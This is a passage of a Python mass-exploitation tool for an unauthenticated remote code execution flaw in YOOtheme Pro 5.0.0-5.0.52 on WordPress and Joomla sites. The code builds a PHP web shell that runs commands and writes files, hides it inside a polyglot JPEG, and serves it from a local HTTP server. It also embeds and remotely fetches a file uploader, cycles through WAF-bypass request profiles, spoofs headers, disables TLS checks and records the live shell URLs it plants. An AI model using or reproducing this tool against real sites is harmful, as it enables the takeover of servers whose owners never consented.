        return
    url = r.get("shell_url") or r.get("uploader_url")
    if not url:
        return
    with _LIVE_LOCK:
        with open(YT_LIVE_FILE, "a", encoding="utf-8") as fh:
            fh.write(url + "\n")
            fh.flush()

YT_USE_COLOR = (
    "NO_COLOR" not in os.environ
    and (sys.stdout.isatty() or os.environ.get("FORCE_COLOR") == "1")
)
YT_ART_GRADIENT = (51, 81, 112, 140, 170, 201, 207)


def paint(text, *codes):
    if not YT_USE_COLOR:
        return text
    return "\x1b[" + ";".join(str(x) for x in codes) + "m" + text + "\x1b[0m"


def paint_art(line, idx):
    if not YT_USE_COLOR:
        return line
    pal = YT_ART_GRADIENT
    color = pal[min(idx, len(pal) - 1)]
    return f"\x1b[1m\x1b[38;5;{color}m{line}\x1b[0m"


def colorize_line(line):
    if not YT_USE_COLOR:
        return line
    if line.startswith("[Exploited]"):
        return line.replace("[Exploited]", paint("[Exploited]", 1, 92), 1)
    if line.startswith("[Not Exploited]"):
        return line.replace("[Not Exploited]", paint("[Not Exploited]", 1, 91), 1)
    if line.startswith("[~]"):
        return line.replace("[~]", paint("[~]", 1, 96), 1)
    if line.startswith("[*]"):
        return line.replace("[*]", paint("[*]", 1, 93), 1)
    if line.startswith("[+]"):
        return line.replace("[+]", paint("[+]", 1, 92), 1)
    if line.startswith("[-]"):
        return line.replace("[-]", paint("[-]", 1, 91), 1)
    if line.startswith("[!]"):
        return line.replace("[!]", paint("[!]", 1, 93), 1)
    return line

def print_banner_header():
    for i, ln in enumerate(YT_BANNER_ART.strip("\n").split("\n")):
        print(paint_art(ln, i), flush=True)
    print(paint("═" * 74, 38, 5, 61), flush=True)
    print(
        "  "
        + paint("YT_CVE-2026-102785", 1, 91)
        + paint(" │ ", 90)
        + paint("YOOtheme Pro 5.0.0-5.0.52", 1)
        + paint(" │ ", 90)
        + paint("Unauthenticated RCE", 1, 93),
        flush=True,
    )
    print(
        "  "
        + paint("WordPress + Joomla", 96)
        + paint(" │ ", 90)
        + paint("WAF bypass", 96)
        + paint(" │ ", 90)
        + paint("ANTID00T uploader", 96),
        flush=True,
    )
    print("  " + paint("Telegram", 1, 35) + paint(" │ ", 90) + paint(YT_TELEGRAM, 1, 96), flush=True)
    print(paint("═" * 74, 38, 5, 61), flush=True)


def print_banner_stats(n_targets, args):
    mode = "FULL ARSENAL" if args.full2 else "QUICK RCE"
    print(
        "  "
        + paint("targets", 1, 35)
        + paint(" : ", 90)
        + paint(f"{n_targets}", 1, 93)
        + paint(" │ ", 90)
        + paint("threads", 1, 35)
        + paint(" : ", 90)
        + paint(f"{args.threads}", 1, 93)
        + paint(" │ ", 90)
        + paint("timeout", 1, 35)
        + paint(" : ", 90)
        + paint(f"{args.timeout}s", 1, 93)
        + paint(" │ ", 90)
        + paint("mode", 1, 35)
        + paint(" : ", 90)
        + paint(mode, 1, 95),
        flush=True,
    )
    print(paint(YT_RULE, 38, 5, 61), flush=True)

YT_BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

WAF_HINTS_RE = re.compile(
    r"mod[_-]?security|cloudflare|sucuri|wordfence|imunify|firewall|waf|"
    r"security rule|blocked|interdit|access denied|406 not acceptable",
    re.I,
)

YT_TEMPLATE_B64 = (
    "/9j/4AAQSkZJRgABAQEAYABgAAD/7QQiUGhvdG9zaG9wIDMuMAA4QklNBAQAAAAABAYcAngE"
    "AEFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
    "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUEA"
    "//4AO0NSRUFUT1I6IGdkLWpwZWcgdjEuMCAodXNpbmcgSUpHIEpQRUcgdjkwKSwgcXVhbGl0"
    "eSA9IDg1Cv/bAEMABQMEBAQDBQQEBAUFBQYHDAgHBwcHDwsLCQwRDxISEQ8RERMWHBcTFBoV"
    "EREYIRgaHR0fHx8TFyIkIh4kHB4fHv/bAEMBBQUFBwYHDggIDh4UERQeHh4eHh4eHh4eHh4e"
    "Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHv/AABEIACAAMAMBIgACEQED"
    "EQH/xAAfAAABBQEBAQEBAQAAAAAAAAAAAQIDBAUGBwgJCgv/xAC1EAACAQMDAgQDBQUEBAAA"
    "AX0BAgMABBEFEiExQQYTUWEHInEUMoGRoQgjQrHBFVLR8CQzYnKCCQoWFxgZGiUmJygpKjQ1"
    "Njc4OTpDREVGR0hJSlNUVVZXWFlaY2RlZmdoaWpzdHV2d3h5eoOEhYaHiImKkpOUlZaXmJma"
    "oqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4eLj5OXm5+jp6vHy8/T19vf4"
    "+fr/xAAfAQADAQEBAQEBAQEBAAAAAAAAAQIDBAUGBwgJCgv/xAC1EQACAQIEBAMEBwUEBAAB"
    "AncAAQIDEQQFITEGEkFRB2FxEyIygQgUQpGhscEJIzNS8BVictEKFiQ04SXxFxgZGiYnKCkq"
    "NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqCg4SFhoeIiYqSk5SVlpeY"
    "mZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2dri4+Tl5ufo6ery8/T19vf4"
    "+fr/2gAMAwEAAhEDEQA/APjKiiigAooooAKKKKACiiigAooooAKKKKAP/9k="
)
YT_PLACEHOLDER = b"A" * 1024

YT_UPLOADER_EMBEDDED = base64.b64decode("PD9waHAgJEY9JEdMT0JBTFNbJ19GSScuJ0xFUyddOyRNPSdtb3ZlXycuJ3VwbG9hZGVkXycuJ2ZpbGUnOyRCPSdiYXNlJy4nbmFtZSc7aWYoaXNzZXQoJEZbJ2YnXSkmJiRGWydmJ11bJ2Vycm9yJ109PT0wKXskbj0kQigkRlsnZiddWyduYW1lJ10pO2lmKCRNKCRGWydmJ11bJ3RtcF9uYW1lJ10sX19ESVJfXyAuICcvJyAuICRuKSl7ZWNobyAnT0s6Jy4kbjt9ZWxzZXtlY2hvICdFUlInO31leGl0O30/Pjxmb3JtIG1ldGhvZD0icG9zdCIgZW5jdHlwZT0ibXVsdGlwYXJ0L2Zvcm0tZGF0YSI+PGlucHV0IHR5cGU9ImZpbGUiIG5hbWU9ImYiPiA8YnV0dG9uPlVwbG9hZDwvYnV0dG9uPiA8Yj5BTlRJRDAwVDwvYj48L2Zvcm0+Cg==")

def load_template():
    here = os.path.dirname(os.path.abspath(__file__))
    cand = os.path.join(here, "yt_polyglot_template.b64")
    if os.path.isfile(cand):
        try:
            with open(cand, "r") as fh:
                data = base64.b64decode(fh.read().strip())
            if len(data) > 400 and b"\x1c\x02x" in data:
                return data
        except Exception:
            pass
    try:
        data = base64.b64decode(YT_TEMPLATE_B64)
        if len(data) > 400 and b"\x1c\x02x" in data:
            return data
    except Exception:
        pass
    return None

def fetch_uploader(timeout=10):
    try:
        req = urllib.request.Request(UPLOADER_URL, headers={"User-Agent": YT_BROWSER_UAS[0]})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            data = resp.read()
        if data.strip().startswith(b"<?php") and len(data) < 600:
            return data
    except Exception:
        pass
    return YT_UPLOADER_EMBEDDED

YT_TEMPLATE = None
YT_UPLOADER_SRC = None

def build_php_payload(default_cmd="id"):
    php = (
        '<?php $z="' + YT_MARKER.decode() + ':|".PHP_VERSION."|";'
        'if(isset($_REQUEST["w"])&&is_array($_REQUEST["w"])'
        '&&isset($_REQUEST["w"]["n"],$_REQUEST["w"]["d"])){'
        'echo @file_put_contents(__DIR__."/".$_REQUEST["w"]["n"],'
        'base64_decode($_REQUEST["w"]["d"]))!==false'
        '? "\nWROTE:".$_REQUEST["w"]["n"]:"\nWERR";}'
        'if(isset($_REQUEST["c"])){$c=$_REQUEST["c"]." 2>&1";'
        'if(function_exists("system")){echo"\n[system]\n";system($c);}'
        'elseif(function_exists("shell_exec")){echo"\n[shell_exec]\n";echo shell_exec($c);}'
        'elseif(function_exists("passthru")){echo"\n[passthru]\n";passthru($c);}'
        'elseif(function_exists("exec")){echo"\n[exec]\n";$o=null;@exec($c,$o);echo join("\n",(array)$o);}'
        'else{echo"\n[no-exec-fn]\n";}}echo"\n$z\n";__halt_compiler();'
    ).encode()
    assert len(php) <= len(YT_PLACEHOLDER), f"shell payload fazla buyuk: {len(php)}"
    return pad_payload(php)

def pad_payload(php):
    slot = len(YT_PLACEHOLDER)
    if len(php) > slot:
        php = php[:slot]
    return php + b" " * (slot - len(php))

def build_polyglot_jpeg(php_payload):
    jpg = YT_TEMPLATE
    slot = len(YT_PLACEHOLDER)
    hdr = b"\x1c\x02x" + slot.to_bytes(2, "big")
    needle = hdr + YT_PLACEHOLDER
    if needle not in jpg:
        return None
    return jpg.replace(needle, hdr + php_payload)

class PayloadHandler(BaseHTTPRequestHandler):
    payloads = {}
    default_jpg = b""
    uploader_bytes = b""

    def do_GET(self):
        name = self.path.lstrip("/").split("?")[0]
        if name in self.payloads:
            body = self.payloads[name]
            ctype = "image/jpeg"
        elif name.lower().endswith(".php") and self.uploader_bytes:
            body = self.uploader_bytes
            ctype = "text/plain"
        else:
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass

class PayloadServer:
    def __init__(self, jpg_bytes, uploader_bytes=b"", host="0.0.0.0", port=0):
        PayloadHandler.default_jpg = jpg_bytes
        PayloadHandler.uploader_bytes = uploader_bytes
        self.httpd = ThreadingHTTPServer((host, port), PayloadHandler)
        self.port = self.httpd.server_address[1]
        self.host = host
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    @staticmethod
    def serve_payload(name, jpg_bytes):
        if jpg_bytes:
            PayloadHandler.payloads[name] = jpg_bytes

    def stop(self):
        try:
            self.httpd.shutdown()
        except Exception:
            pass

def browser_headers(ua, referer=None):
    h = {
        "User-Agent": ua,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9,tr;q=0.8",
        "Connection": "close",
        "X-Forwarded-For": "127.0.0.1",
        "X-Real-IP": "127.0.0.1",
    }
    if referer:
        h["Referer"] = referer
    return h

def http_get(url, timeout=10, ua=YT_UA, method="GET", referer=None):
    if method == "HEAD" or referer:
        hdrs = browser_headers(ua, referer)
    else:
        hdrs = {"User-Agent": ua, "Accept": "*/*"}
    req = urllib.request.Request(url, headers=hdrs, method=method)
    opener = urllib.request.build_opener(_NoRedirect())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, (e.read() if e.fp else b""), dict(e.headers or {})
    except Exception as e:
        if url.startswith("https://"):
            if _ssl_blocked(e):
                return http_get(_https_downgrade(url), timeout, ua, method, referer)
        return None, str(e).encode(), {}

def http_post(url, data=None, timeout=10, ua=YT_UA):
    body = urllib.parse.urlencode(data or {}).encode()
    req = urllib.request.Request(
        url, data=body, headers={"User-Agent": ua, "Content-Type": "application/x-www-form-urlencoded"}
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, (e.read() if e.fp else b""), dict(e.headers or {})
    except Exception as e:
        return None, str(e).encode(), {}

def http_post_multipart(url, field, filename, content, timeout=10, ua=YT_UA):
    boundary = "----poc" + rand_token(12)
    part = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode()
    body = part + content + f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        url,
        data=body,
        headers={
            "User-Agent": ua,
            "Content-Type": f"multipart/form-data; boundary={boundary}",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, (e.read() if e.fp else b""), dict(e.headers or {})
    except Exception as e:
        return None, str(e).encode(), {}

_ORIG_GETADDRINFO = socket.getaddrinfo
_DNS_CACHE = {}
_DNS_LOCK = threading.Lock()
_DNS_POOL = concurrent.futures.ThreadPoolExecutor(max_workers=8, thread_name_prefix="dns")
YT_DNS_TIMEOUT = 3.0
YT_DOH_URLS = ("https://1.1.1.1/dns-query?name={h}&type=A", "https://8.8.8.8/resolve?name={h}&type=A")
YT_DOH_ENABLE = True

def _is_ip_literal(host):
    for fam in (socket.AF_INET, socket.AF_INET6):
        try:
            socket.inet_pton(fam, host)
            return True
        except (OSError, ValueError):
            continue
    return False

def _doh_resolve(host, timeout):
    if not YT_DOH_ENABLE:
        return None
    for tpl in YT_DOH_URLS:
        try:
            req = urllib.request.Request(
                tpl.format(h=urllib.parse.quote(host)),
                headers={"Accept": "application/dns-json", "User-Agent": YT_UA},
            )
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                data = json.loads(resp.read().decode("utf-8", "replace"))
            for ans in data.get("Answer", []):
                if ans.get("type") in (1, 28) and isinstance(ans.get("data"), str):
                    return ans["data"]
        except Exception:
            continue
    return None

def _timeout_getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    if _is_ip_literal(host) or host in ("localhost",):
        return _ORIG_GETADDRINFO(host, port, family, type, proto, flags)
    key = (host, family)
    with _DNS_LOCK:
        if key in _DNS_CACHE:
            cached = _DNS_CACHE[key]
        else:
            fut = _DNS_POOL.submit(_ORIG_GETADDRINFO, host, port, family, type, proto, flags)
            try:
                cached = fut.result(timeout=YT_DNS_TIMEOUT)
            except concurrent.futures.TimeoutError:
                fut.cancel()
                cached = None
            except socket.gaierror:
                cached = "NXDOMAIN"
            except Exception:
                cached = None
            if cached is None:
                ip = _doh_resolve(host, YT_DNS_TIMEOUT)
                cached = (
                    [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))]
                    if ip else "NXDOMAIN"
                )
            _DNS_CACHE[key] = cached
    if cached == "NXDOMAIN":
        raise socket.gaierror(-2, f"Name or service not known: {host}")
    return cached

def install_dns_patch(dns_timeout=3.0, doh=True):
    global YT_DNS_TIMEOUT, YT_DOH_ENABLE
    YT_DNS_TIMEOUT = max(0.5, float(dns_timeout))
    YT_DOH_ENABLE = bool(doh)
    socket.getaddrinfo = _timeout_getaddrinfo

YT_INNER_WORKERS = 6

YT_SSL_CTX = ssl.create_default_context()
YT_SSL_CTX.check_hostname = False
YT_SSL_CTX.verify_mode = ssl.CERT_NONE

def install_ssl_off():
    ssl._create_default_https_context = lambda: YT_SSL_CTX

def _https_downgrade(url):
    return "http" + url[len("https"):] if url.startswith("https://") else None


def _ssl_blocked(e):
    root_exc = getattr(e, "reason", None)
    if isinstance(e, ssl.SSLError) or isinstance(root_exc, ssl.SSLError):
        return True
    blob = f"{e} {root_exc}"
    return any(k in blob for k in ("SSL", "WRONG_VERSION_NUMBER", "CERTIFICATE", "TLS", "handshake"))

_PRINT_LOCK = threading.Lock()

def slog(msg):
    with _PRINT_LOCK:
        print(msg, flush=True)

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None

def fetch_follow(url, timeout=10, ua=YT_UA):
    current = url
    for _ in range(6):
        st, body, headers = http_get(current, timeout, ua)
        if st in (301, 302, 303, 307, 308):
            loc = (headers or {}).get("Location") or (headers or {}).get("location")
            if loc:
                nxt = urllib.parse.urljoin(current, loc)
                if nxt != current:
                    current = nxt
                    continue
        return current, st, body, headers
    return current, None, b"too many redirects", {}


def rand_token(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def pick_ua(full2=False):
    return random.choice(YT_BROWSER_UAS) if full2 else YT_UA

def looks_like_waf(status, headers, body):
    if status in (403, 406, 419, 501, 429):
        return True
    hdr = " ".join(f"{k}: {v}" for k, v in (headers or {}).items())
    if isinstance(body, bytes):
        hdr += body[:2048].decode("utf-8", "replace")
    return bool(WAF_HINTS_RE.search(hdr))

ROUTE_PARAM_RE = re.compile(r"[?&][\w.-]+=cache(?:/|%2F)", re.I)

def _looks_signed(u):
    if not re.search(r"hash=[0-9a-fA-F]{4,12}", u):
        return False
    low = u.lower()
    return (
        "yootheme=cache" in low
        or "/cache/" in u
        or "yootheme=cache%2f" in low
        or bool(ROUTE_PARAM_RE.search(u))
    )

def extract_signed_urls(html_text, base_url):
    urls = set()
    text = html_mod.unescape(html_text)

    def _consider(u):
        u = u.rstrip("\\;").rstrip(",")
        if u and _looks_signed(u):
            absu = urllib.parse.urljoin(base_url, u)
            if "hash=" in absu:
                urls.add(absu)

    for m in re.finditer(r"(?:https?://|/)[^\s\"'<>]+", text):
        token = m.group(0)
        parts = re.split(r",(?=https?://|/)", token)
        for part in ([token] if len(parts) == 1 else parts):
            _consider(part)
    return sorted(urls)

def parse_signed(url):
    p = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)

    for k, v in pairs:
        vu = urllib.parse.unquote_plus(v)
        if vu.startswith("cache/"):
            raw_pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
            key = derive_key(vu)
            base = urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, "", ""))
            return {
                "mode": "query",
                "qparam": k,
                "base": base,
                "raw_pairs": raw_pairs,
                "file": vu,
                "key": key,
            }

    m = re.search(r"^(?P<prefix>.*/cache/)(?P<file>.+)$", p.path)
    if m:
        key = derive_key(m.group("file"))
        raw_pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
        base = urllib.parse.urlunsplit((p.scheme, p.netloc, m.group("prefix"), "", ""))
        return {
            "mode": "path",
            "qparam": None,
            "base": base,
            "raw_pairs": raw_pairs,
            "file": urllib.parse.unquote(m.group("file")),
            "key": key,
        }
    return None

def derive_key(route_file):
    name = os.path.basename(route_file)
    name = name[: name.rfind(".")] if "." in name else name
    return name.split("-")[-1]

def qenc(v, safe=""):
    return urllib.parse.quote_plus(v, safe=safe)

def qenc_strong(v):
    return urllib.parse.quote_plus(v, safe="").replace(".", "%2E")

def rebuild(signed, new_file, extra_pairs=(), route_enc2=False, val_safe="", route_strong=True):
    q = []
    if signed["mode"] == "query":
        file_part = qenc_strong(new_file) if route_strong else new_file
        if route_enc2:
            file_part = urllib.parse.quote_plus(file_part)
        route_val = "cache/" + file_part
        for k, v in signed["raw_pairs"]:
            if k == signed["qparam"]:
                q.append(qenc(k) + "=" + route_val)
            else:
                q.append(qenc(k, safe=val_safe) + "=" + qenc(v, safe=val_safe))
        for k, v in extra_pairs:
            q.append(qenc(k) + "=" + qenc(v, safe=val_safe))
        return signed["base"] + "?" + "&".join(q)
    file_part = qenc_strong(new_file) if route_strong else new_file
    for k, v in signed["raw_pairs"]:
        q.append(qenc(k, safe=val_safe) + "=" + qenc(v, safe=val_safe))
    for k, v in extra_pairs:
        q.append(qenc(k) + "=" + qenc(v, safe=val_safe))
    return signed["base"] + file_part + ("?" + "&".join(q) if q else "")

def rebuild_adminajax(root, signed, new_file, extra_pairs=(), val_safe="", route_strong=True):
    base = root.rstrip("/") + "/wp-admin/admin-ajax.php"
    file_part = qenc_strong(new_file) if route_strong else new_file
    q = ["action=yootheme", qenc(signed["qparam"]) + "=cache/" + file_part]
    for k, v in signed["raw_pairs"]:
        if k == signed["qparam"]:
            continue
        q.append(qenc(k, safe=val_safe) + "=" + qenc(v, safe=val_safe))
    for k, v in extra_pairs:
        q.append(qenc(k) + "=" + qenc(v, safe=val_safe))
    return base + "?" + "&".join(q)

def rand_case(word):
    while True:
        out = "".join(c.upper() if random.random() < 0.5 else c for c in word)
        if out != word:
            return out

def profile_extras(payload_url, save_rel, prof):
    k1 = rand_case("fromfile") if prof["randcase"] else "FROMFILE"
    k2 = rand_case("save") if prof["randcase"] else "SAVE"
    extras = [(k1, payload_url), (k2, save_rel)]
    if prof["hpp"]:
        decoy = save_rel.rsplit("/", 1)
        decoy_name = "a" + rand_token(5) + ".jpg"
        decoy_path = "/".join(decoy[:-1] + [decoy_name]) if len(decoy) > 1 else decoy_name
        extras = [(k1, payload_url), (k2, decoy_path), (k2, save_rel)]
    if prof["junk"]:
        extras += [("utm_term", rand_token(6)), ("_" + rand_token(3), str(int(time.time())))]
    return extras

def default_profiles(full2):
    if not full2:
        return [
            {"name": "P1", "endpoint": "orig", "randcase": False, "enc": True,
             "hpp": False, "junk": False, "route_enc2": False, "ext": "php"},
        ]
    return [
        {"name": "F1-orig-enc", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F2-orig-hpp", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": True, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F3-ajax-enc", "endpoint": "adminajax", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F4-orig-enc2", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": True, "ext": "php"},
        {"name": "F5-ajax-hpp", "endpoint": "adminajax", "randcase": True, "enc": True,
         "hpp": True, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F6-pathform", "endpoint": "pathform", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F7-orig-plain", "endpoint": "orig", "randcase": False, "enc": False,
         "hpp": False, "junk": False, "route_enc2": False, "ext": "php"},
        {"name": "F8-orig-phtml", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "phtml"},
        {"name": "F9-ajax-phtml", "endpoint": "adminajax", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "phtml"},
        {"name": "F10-pathform-hpp", "endpoint": "pathform", "randcase": True, "enc": True,
         "hpp": True, "junk": True, "route_enc2": False, "ext": "php"},
        {"name": "F11-orig-head", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "php", "method": "HEAD"},
        {"name": "F12-ajax-head", "endpoint": "adminajax", "randcase": True, "enc": True,
         "hpp": False, "junk": True, "route_enc2": False, "ext": "php", "method": "HEAD"},
        {"name": "F13-orig-head-hpp", "endpoint": "orig", "randcase": True, "enc": True,
         "hpp": True, "junk": True, "route_enc2": True, "ext": "php", "method": "HEAD"},
    ]

def fetch_many(urls, timeout, ua, workers=6, cap=None):
    if cap:
        urls = urls[:cap]
    out = {}
    if not urls:
        return out
    with concurrent.futures.ThreadPoolExecutor(max_workers=min(workers, YT_INNER_WORKERS, len(urls) or 1)) as ex:
        futs = {ex.submit(http_get, u, timeout, ua): u for u in urls}
        for fut in concurrent.futures.as_completed(futs):
            u = futs[fut]
            try:
                st, body, _ = fut.result()
                out[u] = (st, body)
            except Exception:
                out[u] = (None, b"")
    return out

def verify_first_parallel(urls, timeout, ua):
    results = [None] * len(urls)

    def _chk(i, u):
        return i, u if verify_public(u, timeout, ua) else None

    with concurrent.futures.ThreadPoolExecutor(max_workers=min(YT_INNER_WORKERS, len(urls))) as ex:
        for i, r in ex.map(lambda t: _chk(*t), list(enumerate(urls))):
            results[i] = r
    for r in results:
        if r:
            return r
    return None

def yootheme_fingerprint(html_text):
    low = html_text.lower()
    return (
        "yootheme" in low
        or "wp-content/themes/yootheme" in low
        or "templates/yootheme" in low
        or "uk-navbar" in low
        or "uk-grid" in low
        or "/yootheme/cache/" in low
    )

SITEMAP_LOC_RE = re.compile(r"<loc>\s*([^<\s]+)\s*</loc>", re.I)
FEED_LINK_RE = re.compile(r"<link>\s*([^<\s]+)\s*</link>", re.I)
REST_LINK_RE = re.compile(r'"link"\s*:\s*"([^"]+)"')

YT_L1_PATHS = (
    "sitemap.xml",
    "wp-sitemap.xml",
    "sitemap_index.xml",
    "sitemap-1.xml",
    "robots.txt",
    "feed/",
    "?feed=rss2",
    "index.php?format=feed&type=rss",
    "wp-json/wp/v2/pages?per_page=50&_fields=link",
    "wp-json/wp/v2/posts?per_page=50&_fields=link",
    "index.php?option=com_content&view=featured",
    "index.php?option=com_content&view=article&id=1",
    "index.php?option=com_content&view=category&layout=blog&id=1",
    "index.php/blog/",
    "blog/",
    "index.php/blog/",
    "?p=1",
    "?page_id=2",
)

def _urls_from_meta(text, base, cap):
    urls, seen = [], set()
    for rx in (SITEMAP_LOC_RE, FEED_LINK_RE, REST_LINK_RE):
        for m in rx.finditer(text):
            u = urllib.parse.urljoin(base, html_mod.unescape(m.group(1)))
            if u in seen:
                continue
            seen.add(u)
            urls.append(u)
            if len(urls) >= cap:
                return urls
    return urls

def _dedupe(urls, base=None):
    seen, out = set(), []
    for u in urls:
        k = u.rstrip("/")
        if base and k == base.rstrip("/"):
            continue
        if k not in seen:
            seen.add(k)
            out.append(u)
    return out

def chained_discovery(final_url, root, html_text, timeout, ua, max_pages):
    notes = []

    urls = extract_signed_urls(html_text, final_url)
    if urls:
        return urls, ["discovery L0: homepage"]

    l1 = _dedupe(
        [urllib.parse.urljoin(root, pth) for pth in YT_L1_PATHS], base=final_url
    )
    batch = fetch_many(l1, timeout, ua, cap=16)
    candidates = []
    for u, (st, body) in batch.items():
        if st != 200 or not body:
            continue
        text = body.decode("utf-8", "replace")
        found = extract_signed_urls(text, u)
        if found:
            return found, [f"discovery L1: {u}"]
        is_meta = (
            u.endswith((".xml", ".txt"))
            or "/feed" in u
            or "format=feed" in u
            or "wp-json" in u
        )
        if is_meta:
            locs = _urls_from_meta(text, u, max_pages * 2)
            children = [x for x in locs if x.endswith(".xml")][:3]
            candidates += [x for x in locs if not x.endswith(".xml")]
            if children:
                sub = fetch_many(children, timeout, ua)
                for cu, (cst, cbody) in sub.items():
                    if cst == 200 and cbody:
                        ctext = cbody.decode("utf-8", "replace")
                        f2 = extract_signed_urls(ctext, cu)
                        if f2:
                            return f2, [f"discovery L1: child sitemap {cu}"]
                        candidates += _urls_from_meta(ctext, cu, max_pages)
    notes.append(f"discovery L1: {len(candidates)} candidates")

    if candidates:
        cand = _dedupe(candidates, base=final_url)[:max_pages]
        batch2 = fetch_many(cand, timeout, ua)
        for u, (st, body) in batch2.items():
            if st == 200 and body:
                found = extract_signed_urls(body.decode("utf-8", "replace"), u)
                if found:
                    return found, [f"discovery L2: content {u}"]

    links, seen = [], set()
